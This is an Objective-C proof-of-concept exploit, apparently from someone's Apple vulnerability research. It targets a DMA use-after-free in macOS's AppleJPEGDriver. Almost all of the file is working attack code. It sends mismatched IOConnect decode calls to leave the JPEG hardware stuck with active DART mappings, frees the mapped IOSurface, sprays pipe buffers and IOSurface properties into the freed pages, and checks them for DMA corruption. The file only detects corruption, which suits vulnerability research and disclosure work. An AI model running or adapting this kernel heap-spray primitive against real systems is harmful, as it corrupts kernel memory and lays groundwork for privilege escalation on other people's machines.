/*
 * v047_dma_uaf.m — DMA Use-After-Free via setPowerState timeout
 *
 * Exploits V-047c: mismatched decode leaves JPEG hardware stuck with
 * active DART mappings to IOSurface pages. We free the IOSurface
 * during the 10-second setPowerState window, then spray kernel objects
 * into the freed physical pages. When the hardware eventually writes
 * (or the driver cleans up), it corrupts the new objects.
 *
 * Chain:
 *   1. Create IOSurface, decode with mismatched dims → hardware stuck
 *   2. Free IOSurface → physical pages returned to allocator
 *   3. Spray pipe buffers / IOSurface properties into freed pages
 *   4. Wait for hardware timeout / cleanup → DMA write corrupts spray
 *   5. Read back spray objects → detect corruption
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -framework IOSurface \
 *         -O2 -fobjc-arc -o v047_dma_uaf v047_dma_uaf.m
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurface.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/time.h>

static int logfd = -1;

static void logmsg(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int len = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    printf("%s", buf);
    if (logfd >= 0) {
        write(logfd, buf, len);
        fcntl(logfd, F_FULLFSYNC);
    }
}

static uint64_t now_ms(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return (uint64_t)tv.tv_sec * 1000 + tv.tv_usec / 1000;
}

int main() {
    logfd = open("/Users/dmaynor/code/apple-vuln-research/.tmp/v047-dma-uaf.log",
                 O_WRONLY | O_CREAT | O_TRUNC, 0644);

    logmsg("=== V-047 DMA Use-After-Free ===\n");
    logmsg("PID=%d UID=%d\n\n", getpid(), getuid());

    /* ---- Phase 1: Create surfaces and trigger stuck hardware ---- */
    logmsg("[Phase 1] Creating surfaces and triggering stuck decode...\n");

    NSDictionary *smallProps = @{
        (id)kIOSurfaceWidth: @16, (id)kIOSurfaceHeight: @16,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };
    NSDictionary *bigProps = @{
        (id)kIOSurfaceWidth: @256, (id)kIOSurfaceHeight: @256,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };

    /* Source — small, will be freed to create UAF */
    IOSurfaceRef srcSurf = IOSurfaceCreate((__bridge CFDictionaryRef)smallProps);
    uint32_t srcID = IOSurfaceGetID(srcSurf);
    size_t srcAlloc = IOSurfaceGetAllocSize(srcSurf);

    /* Fill source with marker pattern */
    IOSurfaceLock(srcSurf, 0, NULL);
    memset(IOSurfaceGetBaseAddress(srcSurf), 0xBB, srcAlloc);
    IOSurfaceUnlock(srcSurf, 0, NULL);

    /* Dest — large */
    IOSurfaceRef dstSurf = IOSurfaceCreate((__bridge CFDictionaryRef)bigProps);
    uint32_t dstID = IOSurfaceGetID(dstSurf);

    logmsg("  Source: 16x16, ID=%u, alloc=%zu\n", srcID, srcAlloc);
    logmsg("  Dest:   256x256, ID=%u, alloc=%zu\n", dstID, IOSurfaceGetAllocSize(dstSurf));

    /* Open JPEG driver */
    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { logmsg("[FAIL] not found\n"); return 1; }
    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr) { logmsg("[FAIL] open: 0x%x\n", kr); return 1; }

    /* Trigger multiple mismatched decodes to ensure hardware gets stuck.
     * Each decode returns success but leaves hardware in bad state. */
    uint8_t input[4096] = {0}, output[4096] = {0};
    *(uint32_t *)(input + 0x00) = dstID;
    *(uint32_t *)(input + 0x04) = 0x4000;
    *(uint32_t *)(input + 0x08) = srcID;
    *(uint32_t *)(input + 0x0c) = 0x10;
    *(uint32_t *)(input + 0x14) = 256;  /* claim 256x256 from 16x16 source */
    *(uint32_t *)(input + 0x18) = 256;
    *(uint64_t *)(input + 0x30) = 1;

    logmsg("  Sending mismatched decodes...\n");
    uint64_t t0 = now_ms();

    for (int i = 0; i < 5; i++) {
        size_t outsz = sizeof(output);
        kr = IOConnectCallStructMethod(conn, 4, input, sizeof(input),
                                       output, &outsz);
        logmsg("    decode %d: 0x%08x\n", i, kr);
    }
    logmsg("  Hardware should now be stuck (DART mappings active)\n\n");

    /* ---- Phase 2: Free the source surface ---- */
    logmsg("[Phase 2] Freeing source IOSurface (pages return to allocator)...\n");

    /* Release our reference — pages go back to kernel */
    CFRelease(srcSurf);
    srcSurf = NULL;
    logmsg("  Source surface released. DART mapping may still point to freed pages.\n\n");

    /* ---- Phase 3: Spray objects into freed pages ---- */
    logmsg("[Phase 3] Spraying kernel objects into freed pages...\n");

    /* Create many pipe buffers — these allocate from the same physical
     * pages that the freed IOSurface used to occupy */
    #define NUM_PIPES 256
    int pipes[NUM_PIPES][2];
    int pipes_created = 0;
    uint8_t pipe_canary[4096];
    memset(pipe_canary, 0x42, sizeof(pipe_canary));  /* canary 'B' */
    *(uint32_t *)pipe_canary = 0xDEADBEEF;

    for (int i = 0; i < NUM_PIPES; i++) {
        if (pipe(pipes[i]) == 0) {
            /* Write canary to pipe buffer — this allocates a kernel page */
            write(pipes[i][1], pipe_canary, sizeof(pipe_canary));
            pipes_created++;
        }
    }
    logmsg("  Created %d pipes with canary data\n", pipes_created);

    /* Also spray IOSurface properties into kalloc zones */
    IOSurfaceRef spraySurf = IOSurfaceCreate((__bridge CFDictionaryRef)smallProps);
    uint8_t *sprayData = malloc(4096);
    memset(sprayData, 0x43, 4096);  /* canary 'C' */
    *(uint32_t *)sprayData = 0xCAFEBABE;

    for (int i = 0; i < 200; i++) {
        *(uint32_t *)(sprayData + 4) = i;
        NSString *key = [NSString stringWithFormat:@"spray_%d", i];
        NSData *val = [NSData dataWithBytes:sprayData length:4096];
        IOSurfaceSetValue(spraySurf, (__bridge CFStringRef)key,
                          (__bridge CFTypeRef)val);
    }
    logmsg("  Created 200 IOSurface property sprays\n\n");

    /* ---- Phase 4: Wait and monitor for corruption ---- */
    logmsg("[Phase 4] Monitoring for DMA corruption...\n");
    logmsg("  setPowerState timeout expected in ~10 seconds\n");
    logmsg("  Checking pipe buffers and IOSurface properties every second\n\n");

    uint8_t readbuf[4096];
    int corruption_detected = 0;

    for (int sec = 0; sec < 15 && !corruption_detected; sec++) {
        sleep(1);
        uint64_t elapsed = now_ms() - t0;
        logmsg("  [%llu ms] Checking...\n", elapsed);

        /* Check pipe buffers for corruption */
        for (int i = 0; i < pipes_created && !corruption_detected; i++) {
            /* Non-blocking read to check if data changed */
            /* We already wrote 4096 bytes — read them back */
            ssize_t n = read(pipes[i][0], readbuf, sizeof(readbuf));
            if (n > 0) {
                uint32_t magic = *(uint32_t *)readbuf;
                if (magic != 0xDEADBEEF) {
                    logmsg("\n  !!! PIPE %d CORRUPTED !!!\n", i);
                    logmsg("  Expected magic: 0xDEADBEEF\n");
                    logmsg("  Got magic:      0x%08x\n", magic);
                    logmsg("  First 32 bytes: ");
                    for (int b = 0; b < 32; b++) logmsg("%02x", readbuf[b]);
                    logmsg("\n");
                    corruption_detected = 1;

                    int evfd = open("/Users/dmaynor/code/apple-vuln-research/.tmp/v047-dma-uaf-evidence.bin",
                                    O_WRONLY | O_CREAT | O_TRUNC, 0644);
                    if (evfd >= 0) { write(evfd, readbuf, n); close(evfd); }
                } else {
                    /* Check body for non-canary bytes */
                    for (int b = 4; b < n; b++) {
                        if (readbuf[b] != 0x42) {
                            logmsg("\n  !!! PIPE %d BYTE %d CORRUPTED: 0x%02x !!!\n",
                                   i, b, readbuf[b]);
                            corruption_detected = 1;

                            int evfd = open("/Users/dmaynor/code/apple-vuln-research/.tmp/v047-dma-uaf-evidence.bin",
                                            O_WRONLY | O_CREAT | O_TRUNC, 0644);
                            if (evfd >= 0) { write(evfd, readbuf, n); close(evfd); }
                            break;
                        }
                    }
                }
                /* Re-write canary for next check */
                write(pipes[i][1], pipe_canary, sizeof(pipe_canary));
            }
        }

        /* Check IOSurface properties */
        for (int i = 0; i < 200 && !corruption_detected; i++) {
            NSString *key = [NSString stringWithFormat:@"spray_%d", i];
            CFTypeRef val = IOSurfaceCopyValue(spraySurf, (__bridge CFStringRef)key);
            if (!val) continue;
            if (CFGetTypeID(val) == CFDataGetTypeID()) {
                const uint8_t *bytes = CFDataGetBytePtr((CFDataRef)val);
                CFIndex len = CFDataGetLength((CFDataRef)val);
                if (len >= 4 && *(uint32_t *)bytes != 0xCAFEBABE) {
                    logmsg("\n  !!! IOSURFACE PROP %d CORRUPTED !!!\n", i);
                    logmsg("  Expected: 0xCAFEBABE, Got: 0x%08x\n",
                           *(uint32_t *)bytes);
                    corruption_detected = 1;
                }
            }
            CFRelease(val);
        }

        if (!corruption_detected)
            logmsg("    clean\n");
    }

    if (corruption_detected) {
        logmsg("\n=== DMA USE-AFTER-FREE CORRUPTION PROVEN ===\n");
        logmsg("Hardware DMA wrote to freed+reallocated pages.\n");
    } else {
        logmsg("\n[*] No corruption detected in 15 seconds.\n");
        logmsg("[*] Hardware may have been cleaned up before writing,\n");
        logmsg("[*] or freed pages weren't reused by our spray.\n");
    }

    /* Cleanup */
    IOServiceClose(conn);
    if (dstSurf) CFRelease(dstSurf);
    if (spraySurf) CFRelease(spraySurf);
    for (int i = 0; i < pipes_created; i++) {
        close(pipes[i][0]);
        close(pipes[i][1]);
    }
    close(logfd);
    free(sprayData);
    return corruption_detected ? 0 : 1;
}
